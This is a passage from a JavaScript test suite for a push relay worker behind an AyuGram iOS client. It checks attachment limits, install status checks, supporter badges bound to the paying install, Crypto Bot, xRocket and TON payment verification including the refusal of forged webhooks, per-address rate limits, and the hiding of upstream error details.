    await attach(new Uint8Array([7]), 'image/jpeg');
    await attach(new Uint8Array([8]), 'image/jpeg');
    assert.equal((await attach(new Uint8Array([9]), 'image/jpeg')).status, 429, 'At most five attachments per report');
    calls.length = 0;
    await press('d:' + ticket.rid);
    assert.ok(calls.find((call) => call.method === 'sendMessage').body.text.includes('Вложений: 5 из 5'));
    const noBot = await worker.fetch(new Request('https://relay.example/stats/attach/' + ticket.rid, { method: 'POST', headers: { 'content-type': 'image/jpeg', 'x-ayugram-token': ticket.token }, body: new Uint8Array([1]) }), { STATS });
    assert.equal(noBot.status, 503, 'Without the bot attachments are refused rather than lost');
    calls.length = 0;
    await press('v:ffffffffffff');
    assert.ok(calls.find((call) => call.method === 'answerCallbackQuery').body.text === 'Жалоба не найдена');

    const sig = (value) => createHash('sha256').update('ayugram-sig|' + value).digest('hex').slice(0, 32);
    let checkCalls = 0;
    const check = async (body, country = 'KZ') => {
      checkCalls += 1;
      const request = new Request('https://relay.example/stats/status', { method: 'POST', headers: { 'cf-connecting-ip': '192.0.2.' + (checkCalls % 250) }, body: JSON.stringify({ id: 'install-0001', accounts: [], check: true, build: 208301, variant: 'standard', status: 'official', source: 'sideload', devices: 1, repo: 'mapix3/AyuGram-iOS', official: true, tsig: sig('OWN1234567'), bsig: sig('org.example.app'), ...body }) });
      Object.defineProperty(request, 'cf', { value: { country } });
      return (await worker.fetch(request, botEnv)).json();
    };
    calls.length = 0;
    assert.deepEqual(await check({}), clean);
    const forkBody = { id: 'fork-000001', status: 'modified', repo: 'scammer/AyuGram-iOS', commit: 'abcdef123456', run: '99', official: false, tsig: sig('EVIL123456'), bsig: sig('com.evil.ayu'), team: 'EVIL123456', teamName: 'Evil LLC', cert: 'Apple Development: Evil', profile: 'Evil profile', bundle: 'com.evil.ayu', device: 'iPhone16,1', os: '26.0' };
    assert.deepEqual(await check(forkBody), clean, 'A fork gets the same clean answer');
    assert.deepEqual(await check({ id: 'dist-000001', source: 'enterprise', tsig: sig('DIST123456'), official: false, bsig: sig('com.dist.app'), team: 'DIST123456', bundle: 'com.dist.app' }), clean);
    assert.deepEqual(await check({ id: 'mod-0000001', status: 'modified', official: true, tsig: '', bsig: sig('org.example.app'), plistBuild: 999999 }), clean);
    assert.equal(calls.length, 0, 'Forks, modified builds and shared builds are not reported to the owner');
    assert.equal([...data.keys()].some((key) => key.startsWith('c:') || key.startsWith('lc:') || key.startsWith('cip:')), false, 'and nothing about them is stored');
    assert.equal((await worker.fetch(new Request('https://relay.example/stats/status', { method: 'POST', body: '{"id":"x"}' }), botEnv)).status, 400, 'A status check still needs an install id');

    const hash777 = await accountHash('777');
    data.set('ban:' + scammerHash, { time: 1, rid, reason: 'scam' });
    data.set('ban:' + hash777, { time: 2, id: '777', reason: 'custom', note: 'old note' });
    data.set('warn:' + scammerHash, { id: rid + '-1', time: 1, rid });
    data.set('blk:t:' + sig('EVIL123456'), { time: 1, cid: 'aaaaaaaaaaaa', reason: 'fork' });
    data.set('blk:r:scammer/ayugram-ios', { time: 1, repo: 'scammer/ayugram-ios', reason: 'fork' });
    data.set('c:aaaaaaaaaaaa', { cid: 'aaaaaaaaaaaa', kind: 'fork', first: 1, seen: Date.now(), installs: ['fork-000001'], notified: true });
    assert.deepEqual(await status([scammerHash, hash777]), clean, 'Accounts banned before are answered as not banned');
    assert.deepEqual(await check(forkBody), clean, 'and copies blocked before are answered as not blocked');
    const kept = [...data.keys()].filter((key) => /^(i|r|q|t):/.test(key)).length;
    data.delete('purged');
    assert.equal((await object.fetch(new Request('https://stats.ayugram.invalid/purge', { method: 'POST' }))).status, 200);
    assert.equal([...data.keys()].some((key) => /^(ban|warn|blk|c):/.test(key)), false, 'The daily sweep erases every old ban, warning, block and copy record');
    assert.equal([...data.keys()].filter((key) => /^(i|r|q|t):/.test(key)).length, kept, 'and leaves installs and reports alone');

    for (const command of ['/bans', '/blocks', '/ban 777', '/unban 777', '/blockrepo scammer/AyuGram-iOS причина', '/unblockrepo scammer/AyuGram-iOS']) {
      calls.length = 0;
      await sendText(command);
      assert.ok(calls.length === 1 && calls[0].method === 'sendMessage' && calls[0].body.text.includes('Баны и блокировки убраны') && !calls[0].body.reply_markup, 'A retired command only says bans are gone: ' + command);
    }
    calls.length = 0;
    await sendText('/bans', 999);
    assert.equal(calls.length, 0, 'Strangers still get no answer');
    for (const old of ['Z:777:resale', 'Z:777:custom', 'V:555:0', 'U:' + rid + ':0', 'X:aaaaaaaaaaaa:0', 'L:0', 'k:aaaaaaaaaaaa', 'K:aaaaaaaaaaaa:fork', 'x:aaaaaaaaaaaa', 'y:aaaaaaaaaaaa']) {
      calls.length = 0;
      await press(old);
      assert.ok(calls.length === 1 && calls[0].method === 'answerCallbackQuery' && calls[0].body.text.includes('Баны и блокировки убраны'), 'An old ban-list or copy button does nothing: ' + old);
    }
    calls.length = 0;
    await sendText('слив исходников в паблик');
    assert.equal(calls.length, 0, 'Plain text after an old reason picker is ignored');
    assert.equal([...data.keys()].some((key) => /^(ban|warn|blk|c|pend):/.test(key) || key === 'pend'), false, 'None of that stores anything');
    assert.deepEqual(await status([hash777]), clean);
    calls.length = 0;
    await sendText('/start');
    const help = calls.find((call) => call.method === 'sendMessage').body.text;
    assert.ok(!/\/bans|\/blockrepo|\/unban/.test(help) && help.includes('/check') && help.includes('/market'), 'The help no longer lists ban commands');
  } finally {
    globalThis.fetch = realFetch2;
  }
}
console.log('push relay: aes128gcm and aesgcm pushes reach Bark');

await testBadges();
async function testBadges() {
  const data = new Map();
  const storage = {
    async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const sent = [];
  const real = globalThis.fetch;
  globalThis.fetch = async (url, init) => { sent.push(JSON.parse(init.body)); return new Response('{"ok":true}'); };
  try {
    const post = (path, body) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', body: JSON.stringify(body) }), env);
    const list = async () => (await (await worker.fetch(new Request('https://relay.example/badges'), env)).json()).items;
    const hook = (update) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify(update) }), env);
    const secret = 'a'.repeat(32);
    const thief = 'b'.repeat(32);
    assert.equal((await post('/badges/set', { id: '500', secret, badge: { symbol: 'crown.fill' } })).status, 403, 'Nobody sets a badge before it is granted');
    assert.deepEqual(await list(), [], 'No supporters yet');
    const requested = await (await post('/badges/request', { id: '500', secret, name: 'Payer' })).json();
    assert.match(requested.code, /^[A-Z0-9]{6}$/, 'A request gets a code');
    assert.ok(sent[0].text.includes(requested.code) && sent[0].reply_markup.inline_keyboard[0][0].callback_data === 'G:' + requested.code, 'The owner is asked to grant');
    assert.equal((await (await post('/badges/request', { id: '500', secret })).json()).code, requested.code, 'Asking again keeps the code');
    assert.equal((await (await post('/badges/status', { id: '500', secret })).json()).granted, false);
    await hook({ callback_query: { id: 'q', from: { id: 999 }, data: 'G:' + requested.code, message: { message_id: 1, chat: { id: 999 } } } });
    assert.deepEqual(await list(), [], 'Only the owner grants');
    await hook({ callback_query: { id: 'q', from: { id: 1272887902 }, data: 'G:' + requested.code, message: { message_id: 1, chat: { id: 1272887902 } } } });
    assert.equal((await list()).length, 1, 'A granted supporter is listed');
    assert.equal((await post('/badges/set', { id: '500', secret: thief, badge: { symbol: 'crown.fill' } })).status, 403, 'Another install cannot change the badge');
    assert.equal((await (await post('/badges/status', { id: '500', secret: thief })).json()).granted, false, 'Another install is not the owner of the badge');
    assert.equal((await post('/badges/set', { id: '500', secret, badge: { symbol: 'crown.fill', emoji: '<b>', shape: 9, top: 'zzzzzz', bottom: 'ff0000', darkGlyph: true } })).status, 200);
    assert.deepEqual((await list())[0], { id: '500', b: { symbol: 'crown.fill', emoji: '', shape: 0, top: '8E61F2', bottom: 'FF0000', darkGlyph: true } }, 'The stored badge is sanitized');
    const verifiedLocks = new Map();
    env.PROFILES = { idFromName(name) { return name; }, get() { return { fetch: async (url, init) => { const input = JSON.parse(init.body); return Response.json({ verified: verifiedLocks.get(input.id) === input.lock }); } }; } };
    const reinstall = 'c'.repeat(32);
    assert.equal((await (await post('/badges/status', { id: '500', secret: reinstall })).json()).granted, false, 'A reinstall without verification does not get the badge');
    verifiedLocks.set('500', await lockOf(reinstall));
    const restored = await (await post('/badges/status', { id: '500', secret: reinstall })).json();
    assert.deepEqual([restored.granted, restored.badge.symbol], [true, 'crown.fill'], 'A reinstall verified through the bot gets the badge back');
    assert.equal((await (await post('/badges/status', { id: '500', secret })).json()).granted, false, 'and the old install no longer owns it');
    assert.equal((await post('/badges/set', { id: '500', secret: reinstall, badge: { symbol: 'crown.fill' } })).status, 200, 'The new install can change the badge');
    const ownerProof = env.PROFILES;
    delete env.PROFILES;
    await hook({ message: { from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/unbadge 500' } });
    assert.deepEqual(await list(), [], 'The owner can take a badge back');
    await hook({ message: { from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/badge 501' } });
    const pendingRestore = await post('/badges/status', { id: '501', secret });
    assert.match(pendingRestore.headers.get('cache-control'), /no-store/);
    assert.deepEqual(await pendingRestore.json(), { granted: false, taken: true, code: '' }, 'An unbound grant offers Restore until its owner is verified');
    assert.equal((await post('/badges/set', { id: '501', secret, badge: {} })).status, 403);
    assert.equal((await (await post('/badges/request', { id: '501', secret })).json()).code, '', 'No duplicate invoice for an unbound grant');
    env.PROFILES = ownerProof;
    verifiedLocks.set('501', await lockOf(secret));
    assert.equal((await (await post('/badges/status', { id: '501', secret })).json()).granted, true, 'The verified installation restores the grant');
    assert.equal((await post('/badges/set', { id: '501', secret, badge: {} })).status, 200);
    assert.equal((await post('/badges/set', { id: '501', secret: thief, badge: {} })).status, 403);
    const bound = structuredClone(data.get('sup:501'));
    await post('/badges/request', { id: '501', secret: thief });
    await hook({ message: { from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/badge 501' } });
    assert.deepEqual(data.get('sup:501'), bound, 'Repeating a manual grant preserves the existing binding and badge');
    data.set('sup:502', { lock: '', time: 1, badge: bound.badge });
    assert.equal((await (await post('/badges/status', { id: '502', secret })).json()).granted, false);
    verifiedLocks.set('502', await lockOf(secret));
    assert.deepEqual((await (await post('/badges/status', { id: '502', secret })).json()).badge, bound.badge, 'The ordinary Restore flow keeps legacy badge styling');
    const pending = await (await post('/badges/request', { id: '503', secret })).json();
    assert.ok(pending.code);
    await hook({ message: { from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/badge 503' } });
    assert.equal((await (await post('/badges/status', { id: '503', secret })).json()).granted, false, 'An outstanding request is not proof of ownership for a manual gift');
    assert.equal(data.has('breq:' + pending.code), false);
    const payer = await (await post('/badges/request', { id: '504', secret })).json();
    const intruder = await (await post('/badges/request', { id: '504', secret: thief })).json();
    assert.ok(intruder.code && intruder.code !== payer.code, 'Another install gets its own code');
    assert.equal(data.get('breq:' + payer.code).lock, await lockOf(secret), 'Another install cannot erase a request that is waiting for payment');
    await hook({ callback_query: { id: 'q', from: { id: 1272887902 }, data: 'G:' + payer.code, message: { message_id: 1, chat: { id: 1272887902 } } } });
    assert.equal((await (await post('/badges/status', { id: '504', secret })).json()).granted, true, 'The first request is still granted to the install that made it');
    assert.equal((await (await post('/badges/status', { id: '504', secret: thief })).json()).granted, false);
    data.set('breq:' + intruder.code, { ...data.get('breq:' + intruder.code), time: 1 });
    data.set('bpend:505', intruder.code);
    data.set('breq:' + intruder.code, { ...data.get('breq:' + intruder.code), id: '505' });
    const renewed = await (await post('/badges/request', { id: '505', secret })).json();
    assert.ok(renewed.code && !data.has('breq:' + intruder.code), 'An expired request is replaced');
    console.log('push relay: supporter badges are granted by the owner and locked to the paying install');
  } finally {
    globalThis.fetch = real;
  }
}
await testBadgePayments();
async function testBadgePayments() {
  const data = new Map();
  const storage = {
    async get(k) { return data.get(k); },
    async put(k, v) { data.set(k, v); },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h', CRYPTOPAY_TOKEN: '1234:test' };
  const invoices = new Map();
  let nextInvoice = 70;
  let tonList = [];
  const rocketInvoices = new Map();
  const owner = [];
  const real = globalThis.fetch;
  const realNow = Date.now;
  let shift = 0;
  Date.now = () => realNow() + shift;
  globalThis.fetch = async (url, init) => {
    const link = String(url);
    const body = init && init.body ? JSON.parse(init.body) : {};
    if (link.startsWith('https://pay.crypt.bot/api/')) {
      assert.equal(init.headers['Crypto-Pay-API-Token'], '1234:test');
      const method = link.slice(26);
      if (method === 'createInvoice') {
        assert.equal(body.fiat, 'USD');
        assert.equal(body.amount, '3');
        const invoice = { invoice_id: nextInvoice++, status: 'active', payload: body.payload, bot_invoice_url: 'https://t.me/CryptoBot?start=IV' + nextInvoice, amount: '3', fiat: 'USD' };
        invoices.set(invoice.invoice_id, invoice);
        return Response.json({ ok: true, result: invoice });
      }
      if (method === 'getInvoices') {
        const ids = body.invoice_ids ? body.invoice_ids.split(',').map(Number) : [...invoices.keys()];
        return Response.json({ ok: true, result: { items: ids.map((id) => invoices.get(id)).filter((item) => item && (!body.status || item.status === body.status)) } });
      }
      if (method === 'getMe') {
        return Response.json({ ok: true, result: { app_id: 1, name: 'AyuGram badges' } });
      }
      if (method === 'getExchangeRates') {
        return Response.json({ ok: true, result: [{ is_valid: true, source: 'TON', target: 'USD', rate: '2.5' }] });
      }
    }
    if (link.startsWith('https://pay.xrocket.tg/')) {
      assert.equal(init.headers['Rocket-Pay-Key'], 'rocket-test');
      if (link === 'https://pay.xrocket.tg/app/info') {
        return Response.json({ success: true, data: { name: 'AyuGram rocket' } });
      }
      if (init.method === 'POST' && link === 'https://pay.xrocket.tg/tg-invoices') {
        assert.deepEqual([body.amount, body.currency, body.numPayments], [3, 'USDT', 1]);
        const invoice = { id: 900 + rocketInvoices.size, amount: body.amount, currency: body.currency, payload: body.payload, status: 'active', link: 'https://t.me/xrocket?start=inv_test' + rocketInvoices.size };
        rocketInvoices.set(String(invoice.id), invoice);
        return Response.json({ success: true, data: invoice });
      }
      const invoice = rocketInvoices.get(link.split('/').pop());
      return invoice ? Response.json({ success: true, data: invoice }) : Response.json({ success: false }, { status: 404 });
    }
    if (link.startsWith('https://toncenter.com/api/v2/getTransactions')) {
      assert.ok(link.includes('UQCvj3aWiCCzawOO5OeRM9C3Ts5n4hc1tep1ZZ7aBYG33Glp'));
      return Response.json({ ok: true, result: tonList });
    }
    if (link.startsWith('https://api.telegram.org/')) {
      owner.push(body);
      return Response.json({ ok: true });
    }
    throw new Error('unexpected fetch ' + link);
  };
  try {
    const post = (path, body) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', body: JSON.stringify(body) }), env);
    const list = async () => (await (await worker.fetch(new Request('https://relay.example/badges'), env)).json()).items.map((item) => item.id);
    const secret = 'c'.repeat(32);
    const first = await (await post('/badges/request', { id: '600', secret, name: 'Crypto' })).json();
    assert.match(first.code, /^[A-Z0-9]{6}$/);
    assert.ok(first.pay.cryptobot.startsWith('https://t.me/CryptoBot?start=IV'), 'A request gets its own Crypto Bot invoice');
    assert.deepEqual([first.pay.ton.amount, first.pay.ton.nano, first.pay.ton.comment], ['1.2', '1200000000', first.code], 'and a TON quote with the code as the comment');
    assert.ok(first.pay.ton.url.startsWith('ton://transfer/UQCvj3aWiCCzawOO5OeRM9C3Ts5n4hc1tep1ZZ7aBYG33Glp?amount=1200000000&text=' + first.code));
    assert.equal(invoices.size, 1);
    shift += 10000;
    const again = await (await post('/badges/status', { id: '600', secret })).json();
    assert.equal(again.granted, false, 'An unpaid invoice grants nothing');
    assert.equal(again.pay.cryptobot, first.pay.cryptobot, 'The invoice is reused');
    assert.equal(invoices.size, 1);
    const invoice = invoices.get(70);
    invoice.status = 'paid';
    invoice.paid_amount = '3';
    invoice.paid_asset = 'USDT';
    const update = JSON.stringify({ update_id: 1, update_type: 'invoice_paid', request_date: new Date().toISOString(), payload: invoice });
    const key = await crypto.subtle.importKey('raw', await crypto.subtle.digest('SHA-256', new TextEncoder().encode('1234:test')), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
    const signature = Buffer.from(await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(update))).toString('hex');
    const hook = (sig) => worker.fetch(new Request('https://relay.example/pay/cryptobot', { method: 'POST', headers: { 'crypto-pay-api-signature': sig }, body: update }), env);
    assert.equal((await hook('0'.repeat(64))).status, 403, 'A forged webhook is refused');
    assert.deepEqual(await list(), [], 'and grants nothing');
    assert.equal((await hook(signature)).status, 200);
    assert.deepEqual(await list(), ['600'], 'A signed invoice_paid webhook grants the badge');
    assert.ok(owner.at(-1).text.includes('автоматически') && owner.at(-1).text.includes('3 USDT') && owner.at(-1).reply_markup.inline_keyboard[0][0].callback_data === 'R:600', 'The owner is told and can take it back');
    assert.equal((await (await post('/badges/status', { id: '600', secret })).json()).granted, true, 'The payer sees the badge');
    assert.equal((await post('/badges/set', { id: '600', secret, badge: { symbol: 'star.fill' } })).status, 200, 'and can edit it');
    assert.equal((await hook(signature)).status, 200, 'A repeated webhook is harmless');
    const paid = structuredClone(data.get('sup:600'));
    const repeatedGrant = await object.fetch(new Request('https://stats.ayugram.invalid/badge-grant-id/600', { method: 'POST' }));
    assert.equal(repeatedGrant.status, 200);
    assert.deepEqual(data.get('sup:600'), paid, 'Repeating a manual grant keeps the payment binding and styling intact');

    const tonSecret = 'd'.repeat(32);
    const ton = await (await post('/badges/request', { id: '601', secret: tonSecret, name: 'Ton' })).json();
    tonList = [{ utime: Math.floor(Date.now() / 1000), transaction_id: { lt: '1', hash: 'h1' }, in_msg: { source: 'EQsender', value: '1000000000', message: ton.code } }];
    shift += 10000;
    assert.equal((await (await post('/badges/status', { id: '601', secret: tonSecret })).json()).granted, false, 'Too little TON grants nothing');
    tonList.push({ utime: Math.floor(Date.now() / 1000), transaction_id: { lt: '2', hash: 'h2' }, in_msg: { source: 'EQsender', value: '1190000000', message: ' ' + ton.code.toLowerCase() + ' ' } });
    shift += 4000;
    assert.equal((await (await post('/badges/status', { id: '601', secret: tonSecret })).json()).granted, false, 'Checks are throttled');
    shift += 6000;
    const paidTon = await (await post('/badges/status', { id: '601', secret: tonSecret })).json();
    assert.equal(paidTon.granted, true, 'A TON transfer with the code in the comment grants the badge');
    assert.ok(owner.at(-1).text.includes('1.19 TON'));
    assert.deepEqual((await list()).sort(), ['600', '601']);

    const cronSecret = 'e'.repeat(32);
    const cron = await (await post('/badges/request', { id: '602', secret: cronSecret, name: 'Cron' })).json();
    tonList.push({ utime: Math.floor(Date.now() / 1000), transaction_id: { lt: '3', hash: 'h2' }, in_msg: { source: 'EQsender', value: '5000000000', message: cron.code } });
    assert.equal(await checkBadgePayments(env), 0, 'A reused TON transaction grants nothing');
    const cronInvoice = [...invoices.values()].find((item) => item.payload === cron.code);
    cronInvoice.status = 'paid';
    assert.equal(await checkBadgePayments(env), 1, 'The scheduled check grants a paid invoice when the app is closed');
    assert.deepEqual((await list()).sort(), ['600', '601', '602']);
    assert.equal(await checkBadgePayments(env), 0, 'Nothing is left to check');
    const rocketEnv = { ...env, XROCKET_TOKEN: 'rocket-test', XROCKET_WEBHOOK_TOKEN: 'hook-test' };
    const rocketPost = (path, body) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', body: JSON.stringify(body) }), rocketEnv);
    const rocketSecret = 'g'.repeat(32);
    const rocket = await (await rocketPost('/badges/request', { id: '604', secret: rocketSecret, name: 'Rocket' })).json();
    assert.ok(rocket.pay.xrocket.startsWith('https://t.me/xrocket?start=inv_test'), 'A request gets its own xRocket invoice');
    const rocketInvoice = [...rocketInvoices.values()].find((item) => item.payload === rocket.code);
    const rocketBody = JSON.stringify({ type: 'invoicePay', data: { id: rocketInvoice.id, payload: rocket.code, status: 'paid' } });
    const rocketKey = await crypto.subtle.importKey('raw', new TextEncoder().encode('hook-test'), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
    const rocketSignature = Buffer.from(await crypto.subtle.sign('HMAC', rocketKey, new TextEncoder().encode(rocketBody))).toString('hex');
    const rocketHook = (sig) => worker.fetch(new Request('https://relay.example/pay/xrocket', { method: 'POST', headers: { 'rocket-pay-signature': sig === undefined ? rocketSignature : sig }, body: rocketBody }), rocketEnv);
    rocketInvoice.status = 'paid';
    assert.equal((await rocketHook('f'.repeat(64))).status, 403, 'An xRocket webhook with a wrong signature is refused');
    assert.ok(!(await list()).includes('604'), 'and grants nothing');
    rocketInvoice.status = 'active';
    assert.equal((await rocketHook()).status, 200);
    assert.ok(!(await list()).includes('604'), 'A webhook alone grants nothing while the invoice is unpaid');
    rocketInvoice.status = 'paid';
    assert.equal((await rocketHook()).status, 200);
    assert.ok((await list()).includes('604'), 'A paid xRocket invoice grants the badge');
    assert.ok(owner.at(-1).text.includes('xRocket') && owner.at(-1).text.includes('3 USDT'));
    const rocketCron = await (await rocketPost('/badges/request', { id: '605', secret: 'h'.repeat(32) })).json();
    [...rocketInvoices.values()].find((item) => item.payload === rocketCron.code).activatedCount = 1;
    assert.equal(await checkBadgePayments(rocketEnv), 1, 'The scheduled check finds paid xRocket invoices too');
    const healthEnv = { ...rocketEnv, STATS_TOKEN: 'stats-test' };
    assert.equal((await worker.fetch(new Request('https://relay.example/badges/health'), healthEnv)).status, 403, 'Payment health needs the stats token');
    const health = await (await worker.fetch(new Request('https://relay.example/badges/health', { headers: { authorization: 'Bearer stats-test' } }), healthEnv)).json();
    assert.deepEqual([health.cryptobot.ok, health.cryptobot.app, health.xrocket.ok, health.xrocket.webhookToken, health.ton.ok, health.ton.rate, health.ton.quote], [true, 'AyuGram badges', true, true, true, 2.5, '1.2'], 'Payment health reports every method');
    assert.ok(!JSON.stringify(health).includes('1234:test') && !JSON.stringify(health).includes('rocket-test') && !JSON.stringify(health).includes('hook-test'), 'and never leaks a token');
    await worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ message: { from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/pay' } }) }), healthEnv);
    assert.ok(owner.at(-1).text.includes('Crypto Bot: ✅') && owner.at(-1).text.includes('xRocket: ✅') && owner.at(-1).text.includes('1.2 TON'), 'The owner checks payments with /pay');
    shift += 10000;
    const tonOnly = { ...env, CRYPTOPAY_TOKEN: '' };
    const plain = await (await worker.fetch(new Request('https://relay.example/badges/request', { method: 'POST', body: JSON.stringify({ id: '603', secret: 'f'.repeat(32) }) }), tonOnly)).json();
    assert.equal(plain.pay.cryptobot, '', 'Without a Crypto Pay token there is no invoice');
    assert.equal(plain.pay.xrocket, '', 'and without an xRocket token no xRocket invoice');
    console.log('push relay: supporter badges unlock by themselves after Crypto Bot, xRocket and TON payments');
  } finally {
    globalThis.fetch = real;
    Date.now = realNow;
  }
}
await testAbuseLimits();
await testRelayPrivacy();
async function testRelayPrivacy() {
  const previousFetch = globalThis.fetch;
  const previousLog = console.log;
  const logs = [];
  const internalDetail = 'upstream diagnostic fixture';
  const request = (path, body, config) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', body }), config);
  const chat = JSON.stringify({ ayugram_mode: 'copilot', messages: [{ role: 'user', content: 'Hello' }] });
  const config = { GROQ_API_KEY: 'local-placeholder' };
  try {
    console.log = (...args) => logs.push(args.join(' '));
    globalThis.fetch = async () => Response.json({ error: { message: internalDetail } }, { status: 401 });
    const assistant = await request('/ai', chat, config);
    assert.equal(assistant.status, 503);
    assert.match(assistant.headers.get('cache-control'), /no-store/);
    assert.deepEqual(await assistant.json(), { error: { message: 'The assistant is unavailable' } });
    const bark = await worker.fetch(new Request('https://relay.example/test/KEY1234567'));
    assert.equal(bark.status, 502);
    assert.equal(bark.headers.get('referrer-policy'), 'no-referrer');
    assert.match(bark.headers.get('cache-control'), /no-store/);
    assert.equal((await bark.text()).trim(), 'Bark refused (401)');
    const image = await request('/ai/image', JSON.stringify({ prompt: 'A flower', image: 'data:image/png;base64,AA==' }), { GEMINI_API_KEY: 'local-placeholder' });
    assert.equal(image.status, 503);
    assert.deepEqual(await image.json(), { error: { message: 'Image generation is unavailable' } });
    globalThis.fetch = async () => { throw new Error(internalDetail); };
    const voice = await request('/ai/transcribe', new Uint8Array([1]), config);
    assert.equal(voice.status, 503);
    assert.deepEqual(await voice.json(), { error: { message: 'Transcription is unavailable' } });
    assert.ok(!logs.join(' ').includes(internalDetail));
    globalThis.fetch = async () => Response.json({ choices: [{ message: { content: 'Hello!' } }] });
    const success = await request('/ai', chat, config);
    assert.equal(success.status, 200);
    assert.equal((await success.json()).choices[0].message.content, 'Hello!');
    assert.match(success.headers.get('cache-control'), /no-store/);
    const rotated = [];
    for (let index = 0; index < 12; index += 1) {
      rotated.push((await worker.fetch(new Request('https://relay.example/ai', { method: 'POST', body: chat, headers: { 'cf-connecting-ip': '2001:db8:9:9:' + index.toString(16) + '::1' } }), config)).status);
    }
    assert.ok(rotated.slice(0, 8).every((status) => status === 200) && rotated.slice(8).every((status) => status === 429), 'Changing the address inside one IPv6 network does not reset the assistant limit');
  } finally {
    globalThis.fetch = previousFetch;
    console.log = previousLog;
  }
}
async function testAbuseLimits() {
  const data = new Map();
  const storage = {
    async get(k) { return data.get(k); },
    async put(k, v) { data.set(k, v); },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, STATS_TOKEN: 'secret-token', PRO_API_KEY: 'x', GROQ_API_KEY: 'gsk_x' };
  assert.equal((await worker.fetch(new Request('https://relay.example/ai/pro', { method: 'POST', body: '{}' }), env)).status, 404, 'The paid assistant is off unless enabled');
  assert.equal((await worker.fetch(new Request('https://relay.example/ai/search?q=x'), env)).status, 404, 'The search debug endpoint needs the stats token');
  const from = (path, body, ip) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', headers: { 'cf-connecting-ip': ip }, body: JSON.stringify(body) }), env);
  const base = { build: 207601, variant: 'standard', source: 'sideload', status: 'official', team: 'OWN1234567', teamName: 'Me', bundle: 'ph.telegra.Telegraph.OWN1234567', os: '26.1', device: 'iPhone17,1' };
  for (let i = 0; i < 12; i += 1) {
    assert.equal((await from('/stats/ping', { ...base, id: 'flood-' + String(i).padStart(4, '0') }, '203.0.113.7')).status, 200);
  }
  assert.equal((await from('/stats/ping', { ...base, id: 'flood-0099' }, '203.0.113.7')).status, 429, 'One address cannot invent installs without end');
  assert.equal((await from('/stats/ping', { ...base, id: 'flood-0001' }, '203.0.113.7')).status, 200, 'Known installs keep pinging');
  assert.equal((await from('/stats/ping', { ...base, id: 'other-0001' }, '203.0.113.8')).status, 200, 'Other addresses are not affected');
  const real = globalThis.fetch;
  globalThis.fetch = async () => new Response('{"ok":true}');
  try {
    let accepted = 0;
    for (let i = 0; i < 12; i += 1) {
      const response = await from('/stats/report', { ...base, id: 'spam-' + String(i).padStart(4, '0'), text: 'spam ' + i }, '198.51.100.9');
      accepted += response.status === 200 ? 1 : 0;
    }
    assert.equal(accepted, 8, 'Changing the install id does not lift the report limit of one address');
    assert.ok(![...data.keys()].some((key) => key.includes('198.51.100.9')), 'Addresses are stored only as salted hashes');
  } finally {
    globalThis.fetch = real;
  }
  console.log('push relay: abuse limits hold per address and the paid assistant is off');
}
await testModerationSignature();
await testLinks();
await testCheck();
async function testModerationSignature() {
  const data = new Map();
  const storage = {
    async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const kp = await crypto.subtle.generateKey('Ed25519', true, ['sign', 'verify']);
  const pkcs8 = Buffer.from(new Uint8Array(await crypto.subtle.exportKey('pkcs8', kp.privateKey))).toString('base64');
  const rawPub = new Uint8Array(await crypto.subtle.exportKey('raw', kp.publicKey));
  const pub = await crypto.subtle.importKey('raw', rawPub, 'Ed25519', true, ['verify']);
  const env = { STATS, STATS_TOKEN: 'secret-token', REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h', MODERATION_KEY: pkcs8 };
  const id = 'install-sign-01';
